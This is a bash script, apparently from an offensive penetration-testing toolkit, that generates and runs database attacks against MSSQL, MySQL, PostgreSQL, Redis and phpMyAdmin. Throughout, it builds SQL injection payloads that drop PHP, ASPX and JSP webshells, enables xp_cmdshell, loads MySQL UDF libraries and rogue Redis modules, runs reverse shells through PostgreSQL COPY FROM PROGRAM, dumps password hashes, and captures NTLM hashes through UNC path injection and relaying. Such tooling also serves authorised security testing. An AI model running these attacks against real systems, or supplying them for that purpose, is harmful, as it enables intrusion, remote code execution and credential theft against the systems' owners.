#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

get_mssql_commands() {
    echo 'MSSQL database commands'
    echo 'SELECT name FROM sys.databases;'
    echo 'Use [database]'
    echo "SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_TYPE = 'BASE TABLE';"
    echo 'Select top 3 * from msdb.dbo.sysusers;'
    echo 'SELECT name, password_hash FROM sys.sql_logins;'
    echo 'SELECT USER_NAME();'
    echo "EXEC sp_linkedservers;"
    get_mssql_injection
    get_mssql_impersonation
    get_mssql_read_files
    get_mssql_principal

}

get_mysql_commands() {
    echo 'MySQL database commands'
    echo 'SHOW DATABASES;'
    echo 'USE [database];'
    echo 'SHOW TABLES;'
    echo 'SELECT * FROM users LIMIT 3;'
    echo 'SELECT * FROM information_schema.columns;'
    echo 'SELECT schema_name from information_schema.schemata;'
    echo 'SELECT table_name FROM information_schema.tables WHERE table_schema = DATABASE();'
    echo 'SELECT column_name FROM information_schema.columns WHERE table_schema = DATABASE();'
    echo 'SELECT User, Password, authentication_string FROM mysql.user;'

}

get_psql_commands() {
    echo 'PostgreSQL database commands'
    echo '\l'
    echo '\c [database]'
    echo '\dt'
    echo 'SELECT * FROM users LIMIT 3;'
    echo 'CREATE OR REPLACE VIEW public.my_roles
AS WITH RECURSIVE cte AS (
         SELECT pg_roles.oid,
            pg_roles.rolname
           FROM pg_roles
          WHERE pg_roles.rolname = CURRENT_USER
        UNION ALL
         SELECT m.roleid,
            pgr.rolname
           FROM cte cte_1
             JOIN pg_auth_members m ON m.member = cte_1.oid
             JOIN pg_roles pgr ON pgr.oid = m.roleid
        )
 SELECT array_agg(cte.rolname) AS my_roles
   FROM cte;'

}

get_sqli_commands() {
    echo 'SQL Injection commands'
    echo "OR 1=1 in (Select $cmd) INTO OUTFILE "   
    echo "Union Select $cmd INTO OUTFILE "
}

get_blind_sqli_commands() {
    echo 'Blind SQL Injection Test Commands'
    echo ''
    echo '=== Time-based Blind SQLi ==='
    echo "' OR (SELECT SLEEP(5)) --"
    echo "' OR IF(1=1, SLEEP(5), 0) --"
    echo "'; WAITFOR DELAY '00:00:05' --"
    echo "' AND (SELECT COUNT(*) FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_SCHEMA=DATABASE() AND SLEEP(5)) --"
    echo ''
    echo '=== Boolean-based Blind SQLi ==='
    echo "' AND 1=1 --"
    echo "' AND 1=2 --"
    echo "' AND (SELECT SUBSTRING(@@version,1,1))='5' --"
    echo "' AND (SELECT SUBSTRING(user(),1,1))='r' --"
    echo "' AND (SELECT COUNT(*) FROM information_schema.tables)>0 --"
    echo ''
    echo '=== Database Detection ==='
    echo "' AND @@version LIKE '%MySQL%' --"
    echo "' AND @@version LIKE '%Microsoft%' --"
    echo "' AND (SELECT sqlite_version()) --"
    echo ''
    echo '=== Data Extraction (Character by Character) ==='
    echo "' AND ASCII(SUBSTRING((SELECT database()),1,1))>64 --"
    echo "' AND ASCII(SUBSTRING((SELECT user()),1,1))=114 --"
    echo "' AND LENGTH((SELECT database()))=8 --"
    echo ''
    echo '=== MSSQL Specific ==='
    echo "' AND (SELECT SUBSTRING(@@version,1,1))='M' --"
    echo "'; IF(1=1) WAITFOR DELAY '00:00:05' --"
    echo ''
    echo '=== Oracle Specific ==='
    echo "' AND (SELECT banner FROM v\$version WHERE rownum=1) LIKE '%Oracle%' --"
    echo "' AND (SELECT COUNT(*) FROM user_tables)>0 --"
}

get_mysql_injection() {

    if [[ -z "$base64_string" ]] && [[ -z "$hexadecimal_string" ]]; then
        if [[ ! -z "$1" ]]; then
            webshell="$1"
        fi    
        if [[ -z $webshell ]]; then
            create_php_web_shell
            webshell=$(cat webshell.php)
        fi
        webshell=$(minimize_script "$webshell")
        if [[ ! -z $webshell_type ]] && [[ $webshell_type == *"base64"* ]]; then
            base64_string=$(echo "$webshell" | base64 -w 0)
        elif [[ ! -z $webshell_type ]] && [[ $webshell_type == *"hex"* ]]; then
            hexadecimal_string=$(echo "$webshell" | xxd -p | tr -d '\n')
        elif [[ -z $webshell_type ]]; then
            hexadecimal_string=$(echo "$webshell" | xxd -p | tr -d '\n')
            base64_string=$(echo "$webshell" | base64 -w 0)
        else
            base64_string=""
            hexadecimal_string=""
        fi
    fi

    if [[ ! -z "$2" ]]; then
        outfile_location=$2
    fi
    if [[ -z "$outfile_location" ]]; then
        if [[ -z $target_os ]] || [[ $target_os == "linux" ]]; then
            outfile_location="/var/www/html/webshell.php"
        elif [[ $target_os == "windows" ]]; then
            outfile_location='C:\\xampp\\htdocs\\webshell.php'
        else
            echo "Target OS is not set or unsupported, using default Linux path for outfile location"
            outfile_location="/var/www/html/webshell.php"
        fi
    fi
    if [[ ! -z "$3" ]]; then
        num_sql_back_null="$3"
    fi
    if [[ -z "$num_sql_back_null" ]]; then
        num_sql_back_null=0
    fi
    if [[ -z "$num_sql_front_null" ]]; then
        num_sql_front_null=0
    fi
    if [[ -z $null_value ]]; then
        null_value="null"
    fi
    if [[ -z $back_null_values ]]; then
        for ((i=1; i<=num_sql_back_null; i++)); do
            back_null_values+=", $null_value"
        done        
    fi
    if [[ -z $front_null_values ]]; then
        for ((i=1; i<=num_sql_front_null; i++)); do
            front_null_values+="$null_value, "
        done        

    fi
    #into is not allowed inside subqueries, so we have to do union select
    local webshell_injection=""
    if [[ ! -z $hexadecimal_string ]]; then
        webshell_injection="0x$hexadecimal_string"
    elif [[ ! -z $base64_string ]]; then
        webshell_injection="FROM_BASE64('$base64_string')"
    else
        webshell_injection="'$webshell'"
    fi
    if [[ ! -z "$sqli_type" ]] && [[ $sqli_type == "union"  ]]; then
        output_cmd=" UNION SELECT $front_null_values $webshell_injection $back_null_values INTO OUTFILE '$outfile_location' FIELDS ESCAPED BY ''; -- //"    
    elif [[ ! -z "$sqli_type" ]] && [[ $sqli_type == "or"  ]]; then
        output_cmd=" OR (1=1) IN SELECT $webshell_injection INTO OUTFILE '$outfile_location' FIELDS ESCAPED BY ''; -- //"
    else
        output_cmd=" SELECT $webshell_injection INTO OUTFILE '$outfile_location' FIELDS ESCAPED BY ''; -- //"
    fi
    echo "$output_cmd"
}

get_mssql_injection_cmd_default() {
    set_powershell_interactive_shell_memory
    cmd="$(encode_powershell "$cmd")"
}

copy_file_mysql() {    
    if [[ -z "$source_file" ]]; then
        if [[ -z "$1" ]]; then
            echo "Source file must be provided"
            return 1
        else
            source_file="$1"
        fi
    fi
    if [[ -z "$destination_file" ]]; then
        if [[ -z "$2" ]]; then
            echo "Destination file must be provided"
            return 1
        else
            destination_file="$2"
        fi
    fi
    echo 'select load_file("'$source_file'") into dumpfile "'$destination_file'";'
}

get_nulls() {
    local count=$1
    local nulls=""
    for ((i=0; i<count; i++)); do
        if [[ $i -gt 0 ]]; then
            nulls+=","
        fi
        nulls+="null"
    done
    echo "$nulls"
}

run_psql() {

    if [[ -z $username ]]; then
        username=postgres
        echo "Username is not set, using default $username"
    fi
    if [[ -z $target_ip ]]; then
        target_ip=$ip
        echo "Target IP is not set, using default $target_ip"
    fi
    if [[ -z $target_port ]]; then
        target_port=5432
        echo "Target port is not set, using default $target_port"
    fi
    if [[ -z $password ]]; then
        password=postgres
        echo "Password is not set, using default $password"
    fi
    local command=""
    if ! pgrep -f "psql -U $username -h $target_ip -p $target_port"; then
        command="PGPASSWORD=$password psql -U $username -h $target_ip -p $target_port"
        echo $command
        eval $command | tee >(remove_color_to_log >> "$log_dir/psql_$target_ip.log")
    else
        echo "psql session already running"
    fi


}


run_mysql() {

    local sql_cmd=""
    if [[ ! -z $1 ]]; then
        echo "$1" > temp.sql
        sql_cmd=" < temp.sql"   
    fi
    if [[ -z $username ]]; then
        username=root
        echo "Username is not set, using default $username"
    fi
    if [[ -z $target_ip ]]; then
        target_ip=$ip
        echo "Target IP is not set, using default $target_ip"
    fi
    if [[ -z $target_port ]]; then
        target_port=3306
        echo "Target port is not set, using default $target_port"
    fi
    local password_option=""
    if [[ ! -z $password ]]; then
        password_option="-p$password"
    fi
    mysql_additional_options="$mysql_additional_options --skip-ssl"
    local proxychain_command=""
    if [[ ! -z $use_proxychain ]] && [[ "$use_proxychain" == "true" ]]; then
        proxychain_command="proxychains -q "
    fi
    local mysql_command="${proxychain_command}mysql -u $username -h $target_ip -P $target_port $password_option $mysql_additional_options $sql_cmd" 
    if [[ ! -z $sql_cmd ]] || ! pgrep -f "mysql -u $username -h $target_ip -P $target_port"; then
        echo "$mysql_command"
        eval "$mysql_command"
    else
        echo "MySQL session already running"
    fi

}

run_redis_cli() {
    if [[ -z $target_ip ]]; then
        target_ip=$ip
        echo "Target IP is not set, using default $target_ip"
    fi
    if [[ -z $target_port ]]; then
        target_port=6379
        echo "Target port is not set, using default $target_port"
    fi
    local password_option=""
    if [[ ! -z $password ]]; then
        password_option="-a $password"
    fi
    local redis_command=""
    if [[ ! -z $1 ]]; then
        redis_command="$1"
    fi
    if [[ ! -z $redis_command ]]; then
        echo "Executing Redis command: $redis_command"
        printf "%s\n" "$redis_command" |redis-cli -h $target_ip -p $target_port $password_option | tee >(remove_color_to_log "$log_dir/redis_$target_ip.log")
        return 0
    fi
    if [[ ! -z $cmd ]] && [[ ! -z $redis_version ]]; then
        echo "Executing command: $cmd, assuming rogue module was loaded"
        redis-cli -h $target_ip -p $target_port $password_option system.exec "$cmd" | tee >(remove_color_to_log "$log_dir/redis_$target_ip.log")
        return 0
    fi
    if ! pgrep -f "redis-cli -h $target_ip"; then
        redis-cli -h $target_ip -p $target_port $password_option | tee >(remove_color_to_log >> "$log_dir/redis_$target_ip.log")
    else
        echo "Redis-cli session already running"
    fi
}

run_derby_cli() {
    local derby_database="$1"
    if [[ -z $derby_database ]]; then
        echo "Derby database is not specified"
        return 1
    fi
    if [[ -z $derby_properties_file ]]; then
        derby_properties_file="ij.properties"
    fi
cat > "$derby_properties_file" <<EOF
ij.connection.derby=jdbc:derby:$derby_database
EOF
    if ! pgrep -f "ij -p $derby_properties_file"; then
        ij -p "$derby_properties_file"
    else
        echo "Derby-cli session already running"
    fi
}

perform_redis_webshell_upload() {
    if [[ -z $webshell ]]; then        
        if [[ -z $webshell_type ]]; then
            webshell_type="php"
        fi
        if [[ $webshell_type == "php" ]]; then
            webshell='<?php system($_REQUEST["cmd"]); ?>'
        elif [[ $webshell_type == "aspx" ]]; then
            webshell='<%@ Page Language="C#" %><%@ Import Namespace="System.Diagnostics" %><%Process.Start(Request["cmd"]);%>'
        elif [[ $webshell_type == "jsp" ]]; then
            webshell='<%Runtime.getRuntime().exec(request.getParameter("cmd"));%>'
        fi
    fi
    if [[ -z $output_path ]]; then
        output_path="/var/www/html"
    fi
    output_cmd="flushall"$'\n'
    output_cmd+="set shell '$webshell'"$'\n'
    output_cmd+="config set dbfilename shell.$webshell_type"$'\n'
    output_cmd+="config set dir $output_path"$'\n'
    output_cmd+="save"$'\n'
    echo "$output_cmd"

}

perform_redis_module_exploit() {
    create_redis_module
    if [[ -z $module_path ]]; then
        echo "module_path is not set"
        return 1
    fi
    echo "MODULE LOAD $module_path/$exploit_output"
    echo "inject_command \"whoami\""
}

create_redis_module() {
    echo "Creating Redis module shared library..."
    exploit_dir="exploit_redis_module"
    if [[ ! -d $exploit_dir ]]; then
        mkdir "$exploit_dir"
    fi
    local redismodule_header_url="https://raw.githubusercontent.com/RedisLabsModules/RedisModulesSDK/refs/heads/master/"
    if [[ -z $redis_version ]]; then
        redismodule_header_url+="redismodule.h"
        redis_version="latest"
    else 
        redismodule_header_url+="$redis_version/redismodule.h"
    fi
    if [[ ! -f "$exploit_dir/redismodule.h" ]]; then
        wget "$redismodule_header_url" -O "$exploit_dir/redismodule.h"
    fi
    linux_c_file_name="redis_module.c"
    if [[ -z $exploit_output ]]; then
        exploit_output="redis_module.so"
    fi
    compile_command="gcc -o $exploit_output -shared -fPIC $linux_c_file_name"
    compile_exploit=true
    create_linux_exploits_generic

}

perform_mysql_udf_exploit() {
    echo "select @@version_compile_os, @@version_compile_machine;"
    echo "select @@plugin_dir ;"
    if [[ -z "$target_arch" ]]; then
        target_arch=linux_amd64
    fi
    local udf_file=""
    if [[ $target_arch == "linux_amd64" ]]; then
        udf_file="lib_mysqludf_sys_64.so"
    elif [[ $target_arch == "linux_i386" ]]; then
        udf_file="lib_mysqludf_sys_32.so"
    elif [[ $target_arch == "windows_x86" ]]; then
        udf_file="lib_mysqludf_sys_32.dll"
    elif [[ $target_arch == "windows_x64" ]]; then
        udf_file="lib_mysqludf_sys_x64.dll"
    else
        echo "Unsupported target OS for MySQL UDF exploit: $target_arch"
        return 1
    fi

    cp "/usr/share/metasploit-framework/data/exploits/mysql/$udf_file" .
    local temp_dir=""
    if [[ $target_arch == *"linux"* ]]; then
        temp_dir="/tmp"
        generate_linux_download "$udf_file" "$temp_dir/$udf_file"
        if [[ -z $cmd ]]; then
            cmd=$(get_bash_reverse_shell)
        fi
    else
        temp_dir='C:\windows\temp'
        generate_windows_download "$udf_file" "$temp_dir\\$udf_file"
    fi
    if [[ -z $plugin_dir ]]; then
        plugin_dir="/usr/lib/mysql/plugin"
    fi


    echo "select load_file('$temp_dir/$udf_file') into dumpfile '$plugin_dir/$udf_file';"
    echo "create function sys_exec returns int soname '$udf_file';"
    echo "create function sys_bineval returns int soname '$udf_file';"
    echo "create function sys_eval returns string soname '$udf_file';"
    echo "select sys_eval('$cmd');"
}

perform_redis_sync_exploit() {
    local cve_dir="redis_sync_exploit"
    local url="https://raw.githubusercontent.com/n0b0dyCN/redis-rogue-server/refs/heads/master/redis-rogue-server.py"
    if [[ ! -d $cve_dir ]]; then
        mkdir -p "$cve_dir"
    fi
    if [[ -z $target_ip ]]; then
        target_ip=$ip
        echo "Target IP is not set, using default $target_ip"
    fi
    if  [[ -z $target_port ]]; then
        target_port=6379
        echo "Target port is not set, using default $target_port"
    fi    
    pushd "$cve_dir" || return 1
    create_redis_module
    cp exploit_redis_module/redis_module.so exp.so
    if [[ ! -f "redis-rogue-server.py" ]]; then
        wget "$url" -O "redis-rogue-server.py"
    fi
    if [[ -z $host_ip ]]; then
        host_ip=$(get_host_ip)
    fi
    if [[ -z $host_port ]]; then
        host_port=6379
    fi
    if pgrep -f "python3 redis-rogue-server.py"; then
        echo "Redis rogue server is already running"
        return 0
    fi
    python3 redis-rogue-server.py --rhost "$target_ip" --rport "$target_port" --lhost "$host_ip" --lport "$host_port"
    popd || return 1
}

get_postgresql_read_files() {
    if [[ -z "$file_path" ]]; then
        file_path="/etc/passwd"
    fi
    echo 'CREATE TABLE read_files(output text);'
    echo "COPY read_files FROM ('$file_path');"
    echo 'SELECT * FROM read_files;'
}

get_postgresql_injection_execute_shell() {

    if [[ -z "$cmd" ]]; then
        cmd=$(get_bash_reverse_shell)
    fi
    echo 'CREATE TABLE shell(output text);'
    echo "COPY shell FROM PROGRAM '$cmd';"
    echo "select * from shell;"

}

get_postgresql_injection() {
    if [[ -z "$cmd" ]]; then
        cmd="cmd"
    fi
    if [[ -z "$outfile_location" ]]; then
        outfile_location="/var/www/html/webshell.php"
    fi
    echo " COPY (SELECT '$cmd') TO \"$outfile_location\""
}

get_mssql_injection() {
    if [[ -z "$cmd" ]]; then
        get_mssql_injection_cmd_default >> $trail_log
    fi
    if [[ -z "$mssql_injection_method" ]]; then
        mssql_injection_method="xp_cmdshell"
    fi
    if [[ "$mssql_injection_method" == "xp_cmdshell" ]]; then
        sql_cmd="EXEC sp_configure 'show advanced options', 1;RECONFIGURE;EXECUTE sp_configure 'xp_cmdshell',1; RECONFIGURE; EXECUTE xp_cmdshell '$cmd' --//"
    elif [[ "$mssql_injection_method" == "ole_automation" ]]; then
        sql_cmd="EXEC sp_configure 'Ole Automation Procedures', 1; RECONFIGURE; DECLARE @shell INT; EXEC sp_OACreate 'WScript.Shell', @shell OUT; EXEC sp_OAMethod @shell, 'Run', NULL, '$cmd'; --//"
    else
        echo "Unsupported mssql injection method: $mssql_injection_method"
        return 1
    fi
    echo "$sql_cmd"
}

get_mssql_impersonation() {

    if [[ -z "$impersonate_username" ]]; then
        impersonate_username="sa"
    fi
    if [[ -z "$impersonation_type" ]]; then
        impersonation_type="login"
    fi
    if [[ "$impersonation_type" == "login" ]]; then
        echo "Select distinct b.name from sys.server_permissions a inner join sys.server_principals b on a.grantor_principal_id = b.principal_id where a.permission_name = 'IMPERSONATE';"
        echo "SELECT pe.state_desc,pe.permission_name,t.name AS target_login,t.is_disabled FROM sys.server_permissions pe JOIN sys.server_principals t ON pe.major_id = t.principal_id WHERE pe.permission_name = 'IMPERSONATE';"
        echo "SELECT d.name AS database_name,d.is_trustworthy_on,sp.name AS owner_login,IS_SRVROLEMEMBER('sysadmin', sp.name) AS owner_is_sysadmin FROM sys.databases d JOIN sys.server_principals sp ON d.owner_sid = sp.sid;"
        echo "SELECT grantee.name AS grantee_login,pe.state_desc AS permission_state,pe.permission_name,ISNULL(target.name, 'ALL LOGINS') AS target_login,target.is_disabled AS target_disabled,IS_SRVROLEMEMBER('sysadmin', target.name) AS target_is_sysadmin FROM sys.server_permissions pe JOIN sys.server_principals grantee ON pe.grantee_principal_id = grantee.principal_id LEFT JOIN sys.server_principals target ON pe.major_id = target.principal_id WHERE pe.permission_name IN ('IMPERSONATE', 'IMPERSONATE ANY LOGIN');"
        echo 'select system_user;'
        echo "execute as login = '$impersonate_username';"
        echo 'select system_user;'
    elif [[ "$impersonation_type" == "user" ]]; then
        echo 'Select user_name();'
        echo 'use msdb;'
        echo "execute as user = 'dbo';"
        echo 'select user_name();'
    fi
    #echo "select is_srvrolemember('sysadmin');"
    #echo "execute as user = '$target_username';"

}

get_mssql_read_files() {
    if [[ -z "$file_path" ]]; then
        file_path="C:\Windows\win.ini"
    fi
    echo "SELECT * FROM OPENROWSET( BULK '$file_path',SINGLE_CLOB) AS Contents;"

}

get_mssql_unc_path_injection() {
    if [[ -z "$host_ip" ]]; then
        host_ip=$(get_host_ip)
    fi
    unc_path="\\\\$host_ip\\test"
    echo "EXEC master..xp_dirtree \"$unc_path\";"
}

create_mssql_custom_assembly() {
    if [[ -z "$target_assembly_dll" ]]; then
        sql_project_output_format="library"
        compile_sql_program
        target_assembly_dll="$target_build_dir/$sql_src_dir.dll"
    fi
    local target_sql_exec_location=""
    if [[ ! -z $target_sql_linked_server ]]; then
        target_sql_exec_location="AT $target_sql_linked_server"
    fi
    output_cmd=""
    local initial_cmd=""
    if [[ ! -z $1 ]]; then
        initial_cmd=$1
    fi
    output_cmd+="$(process_exec_commands "$initial_cmd sp_configure 'show advanced options',1; RECONFIGURE;")"
    output_cmd+="$(process_exec_commands "$initial_cmd sp_configure 'clr enabled',1; RECONFIGURE;")"
    output_cmd+="$(process_exec_commands "$initial_cmd sp_configure 'clr strict security', 0; RECONFIGURE;")"
    if [[ ! -f "$target_assembly_dll" ]]; then
        echo "Error: DLL file not found at $target_assembly_dll"
        return 1
    fi
    local assembly=$(cat $target_assembly_dll | xxd -p | tr -d '\n')
    output_cmd+="$(process_exec_commands "$initial_cmd DROP PROCEDURE IF EXISTS [dbo].[cmdExec];")"
    output_cmd+="$(process_exec_commands "$initial_cmd DROP ASSEMBLY IF EXISTS [myAssembly];")"
    output_cmd+="$(process_exec_commands "$initial_cmd CREATE ASSEMBLY myAssembly FROM 0x$assembly WITH PERMISSION_SET = UNSAFE;")"
    output_cmd+="$(process_exec_commands "$initial_cmd EXEC ('CREATE PROCEDURE [dbo].[cmdExec] @execCommand NVARCHAR (4000) AS EXTERNAL NAME [myAssembly].[StoredProcedures].[cmdExec];')")"
    echo "$output_cmd"
}

delete_mssql_custom_assembly() {
    output_cmd=""
    output_cmd+="$(process_exec_commands "$initial_cmd DROP PROCEDURE IF EXISTS [dbo].[cmdExec];")"
    output_cmd+="$(process_exec_commands "$initial_cmd DROP ASSEMBLY IF EXISTS [myAssembly];")"
    echo "$output_cmd"
}

process_exec_commands() {
    local sql_cmd="$1"
    local target_sql_linked_server="$2"
    sql_cmd=$(escape_sql_quotes "$sql_cmd")
    local target_sql_exec_location=""
    if [[ ! -z $target_sql_linked_server ]]; then
        if [[ $target_sql_linked_server == *"."* ]] && ! [[ $target_sql_linked_server == "["*"]" ]]; then
            target_sql_linked_server="[$target_sql_linked_server]"
        fi
        target_sql_exec_location="AT $target_sql_linked_server"
    fi    
    if [[ ! -z "$target_sql_linked_server" ]]; then
        sql_cmd="EXEC ('$sql_cmd') $target_sql_exec_location;"
        echo "$sql_cmd"
    else
        sql_cmd="EXEC ('$sql_cmd');"
        echo "$sql_cmd"
    fi
    output_cmd="$sql_cmd"
}

double_process_exec_commands() {
    local sql_cmd="$1"
    local linked_out_server="$2"
    local linked_in_server="$3"
    sql_cmd=$(process_exec_commands "$sql_cmd" "$linked_in_server")
    sql_cmd=$(process_exec_commands "$sql_cmd" "$linked_out_server")
    output_cmd="$sql_cmd"
    echo "$output_cmd"
}



process_open_query() {
    local sql_cmd="$1"
    local target_sql_linked_server="$2"
    if [[ ! -z "$target_sql_linked_server" ]]; then
        get_sql_command_open_query "$target_sql_linked_server" "$sql_cmd"
    else
        echo "$sql_cmd"
    fi
}

double_process_open_query() {
    local sql_cmd="$1"
    local linked_out_server="$2"
    local linked_in_server="$3"
    sql_cmd=$(process_open_query "$sql_cmd" "$linked_in_server")
    sql_cmd=$(process_open_query "$sql_cmd" "$linked_out_server")
    output_cmd="$sql_cmd"
    echo "$output_cmd"
}

download_sql_program() {
    compile_sql_program
}

compile_sql_program() {
    if [[ -z "$sql_src_dir" ]]; then
        sql_src_dir="SQL"
    fi
    if [[ -d $sql_src_dir ]]; then
        rm -rf "$sql_src_dir"
    fi
    cp -rf $SCRIPTDIR/../cs/SQL "$sql_src_dir"
    if [[ ! -f "$sql_src_dir/$sql_src_dir.csproj" ]]; then
        cp "$sql_src_dir/SQL.csproj" "$sql_src_dir/$sql_src_dir.csproj"
    fi
    if [[ -z "$sql_project_output_format" ]]; then
        sql_project_output_format="Exe"
    fi
    sed -i -E 's/Exe/'"$sql_project_output_format"'/g' "$sql_src_dir/$sql_src_dir.csproj"
    build_dotnet "$sql_src_dir" 
    unzip -o "$target_zip_file"
    output_cmd=$(generate_windows_download "$target_build_dir/$sql_src_dir.exe" "$sql_src_dir.exe")
    echo "$output_cmd"
}

get_sql_exe_command() {
    local server="$1"
    local database="$2"
    local sql_cmd="$3"
    sql_cmd=$(minimize_script "$sql_cmd")
    sql_cmd=$(escape_double_quotes "$sql_cmd")
    sql_cmd=$(trim "$sql_cmd")
    local path="."
    if [[ ! -z "$temp_dir" ]]; then
        path="$temp_dir"
    fi
    echo "$path\SQL.exe $server $database --% \"$sql_cmd\""
}

get_sql_command_open_query() {
    local target_server="$1"
    local sql_cmd="$2"
    output_cmd=""
    sql_cmd=$(escape_sql_quotes "$sql_cmd")
    sql_cmd=$(minimize_script "$sql_cmd")
    if [[ ! -z "$sql_cmd_escape_options" ]] && [[ "$sql_cmd_escape_options" == *"double_quotes"* ]]; then
        sql_cmd=$(escape_double_quotes "$sql_cmd")
    fi
    output_cmd+="SELECT * FROM OPENQUERY([$target_server], '$sql_cmd');"
    echo "$output_cmd"

}

perform_mssql_unc_path_injection() {
    start_responder
    local sql_cmd=$(get_mssql_unc_path_injection)
    echo "sql_cmd: $sql_cmd"
    run_impacket_mssqlclient "$sql_cmd"
    if [[ -z $target_account ]]; then
        echo "No target account found."
    else
        get_responder_ntlm "$target_account"
        if [[ -f "$hash_file" ]]; then
            hashcat_net_ntlm
        fi
    fi
}

perform_mssql_unc_path_injection_relay() {
    if [[ -z $mssql_target_ip ]]; then
        echo "No MSSQL target IP found."
        return 1
    fi
    local original_ip="$target_ip"
    local target_ip=$mssql_target_ip
    start_ntlmrelay    
    local sql_cmd=$(get_mssql_unc_path_injection)
    target_ip="$original_ip"
    run_impacket_mssqlclient
}

change_sa_password_mssql() {

    if [[ -z $sa_password ]]; then
        sa_password="Password123!"
        echo "Using default SA password: $sa_password"
    fi
    echo "ALTER LOGIN [sa] ENABLE;
ALTER LOGIN [sa] WITH PASSWORD = N'$sa_password';"

}

get_linkedservers_allowed_users() {

local sql_cmd="SELECT 
    s.name AS LinkedServer,
    s.data_source AS RemoteHost,
    COALESCE(p.name, 'ALL UNMAPPED LOGINS (Default)') AS AllowedLocalLogin,
    p.type_desc AS LocalLoginType,
    l.uses_self_credential AS UsesOwnCredentials,
    l.remote_name AS MappedRemoteLogin
FROM sys.linked_logins l
INNER JOIN sys.servers s 
    ON l.server_id = s.server_id
LEFT JOIN sys.server_principals p 
    ON l.local_principal_id = p.principal_id
WHERE s.is_linked = 1
ORDER BY s.name, AllowedLocalLogin;"
    sql_cmd="$(minimize_script "$sql_cmd")"
    echo "$sql_cmd"


}

get_enable_rpc_linkedserver() {
    if [[ -z $target_sql_linked_server ]]; then
        echo "No target SQL linked server specified."
        return 1
    fi
    local sql_cmd="EXEC master.dbo.sp_serveroption
    @server = N'$target_sql_linked_server',
    @optname = N'rpc out', 
    @optvalue = N'true';"
    sql_cmd="$(minimize_script "$sql_cmd")"
    echo "$sql_cmd"
}

get_mssql_principal() {
    local sql_cmd="SELECT  principal_id,
    name AS login_name,
    type_desc,
    is_disabled,
    create_date
FROM sys.server_principals" 
     sql_cmd="$(minimize_script "$sql_cmd")"
    echo "$sql_cmd"
}


login_phpmyadmin() {
    if [[ -z $cookie_jar ]]; then
        cookie_jar=phpmyadmin_cookies.txt
    fi
    if [[ -z "$1" ]]; then
        target_url="$1"
    fi
    if [[ -z $target_url ]]; then
        echo "Target URL is not set"
        return 1

    fi
    hidden_inputs=$(get_post_hidden_inputs "$target_url" "login_form")
    if [[ -z $hidden_inputs ]]; then
        echo "Could not find hidden inputs for phpmyadmin login form"
    else
        echo "Hidden inputs: $hidden_inputs"
        response=$(curl "$target_url/index.php" $proxy_option \
            -b $cookie_jar -c $cookie_jar \
            -d "pma_username=root" \
            -d "pma_password=" \
            -d "$hidden_inputs" )
        echo "Login response: $response"
    fi
}

run_phpmyadmin_dbsql() {
    if [[ -z $target_url ]]; then
        echo "Target URL is not set"
        return 1
    fi
    if [[ -z $sql_cmd ]]; then
        echo "SQL command is not set"
        return 1
    else
        echo "SQL Command: $sql_cmd"
    fi
    hidden_inputs=$(get_post_hidden_inputs "$target_url/db_sql.php?db=mysql" "sqlqueryform")
    echo "Hidden inputs for sqlqueryform: $hidden_inputs"
    if [[ -z $hidden_inputs ]]; then
        echo "Could not find hidden inputs for phpmyadmin sqlqueryform"
    else
        sql_cmd=$(urlencode "$sql_cmd")
        response=$(curl -s "$target_url/import.php" $proxy_option \
            -b $cookie_jar -c $cookie_jar \
            -d "$hidden_inputs"  \
            -d "prev_sql_query=" \
            -d "sql_query=$sql_cmd" \
            -d "sql_delimiter=%3B" \
            -d "fk_checks=1" \
            -d "SQL=Go" )
        echo "$response" > db_query_result.html
    fi    
}